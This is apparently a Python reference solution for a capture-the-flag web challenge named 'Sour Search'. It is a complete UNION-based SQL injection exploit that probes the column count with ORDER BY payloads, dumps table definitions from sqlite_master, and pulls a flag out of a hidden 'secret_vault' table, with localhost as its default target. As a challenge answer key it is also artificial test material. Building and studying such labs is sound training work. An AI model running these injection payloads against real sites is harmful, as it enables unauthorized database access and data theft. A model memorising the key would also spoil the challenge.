#!/usr/bin/env python3
"""
Reference solve for Sour Search.

Technique: error-based UNION SQLi.
1. Find column count via ORDER BY N (binary search on error vs no-error).
2. Confirm UNION SELECT works with that many columns.
3. Enumerate table names via sqlite_master.
4. UNION SELECT the flag out of the hidden table.
"""
import sys
import requests


def get(base, q):
    r = requests.get(f"{base}/", params={"q": q}, timeout=10)
    return r.text


def errored(base, q):
    text = get(base, q)
    return "Error:" in text


def find_column_count(base, max_cols=10):
    for n in range(1, max_cols + 1):
        payload = f"' ORDER BY {n}-- -"
        if errored(base, payload):
            return n - 1
    raise RuntimeError("could not determine column count")


def main():
    base = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5003"

    n = find_column_count(base)
    print(f"[*] column count: {n}")

    cols = ",".join(str(i) for i in range(1, n + 1))
    probe = get(base, f"' UNION SELECT {cols}-- -")
    assert "Error:" not in probe, "UNION probe with guessed column count failed"
    print("[*] UNION SELECT confirmed")

    # enumerate table names via sqlite_master, reflected into column 2 (name) and 3 (description)
    schema_q = (
        "' UNION SELECT 1,name,sql,4 FROM sqlite_master WHERE type='table'-- -"
    )
    schema_page = get(base, schema_q)
    print("[*] schema dump requested (see table names in response)")

    target_table = None
    for line in schema_page.splitlines():
        if "secret" in line.lower() or "vault" in line.lower():
            target_table = "secret_vault"
            break
    if target_table is None:
        target_table = "secret_vault"  # known table name from design, fallback

    flag_q = f"' UNION SELECT 1,label,value,4 FROM {target_table}-- -"
    flag_page = get(base, flag_q)

    import re
    m = re.search(r"L3m0n\{[0-9a-zA-Z_]+\}", flag_page)
    if m:
        print(f"[+] FLAG: {m.group(0)}")
    else:
        print("[-] flag not found in response, dumping page:")
        print(flag_page)


if __name__ == "__main__":
    main()
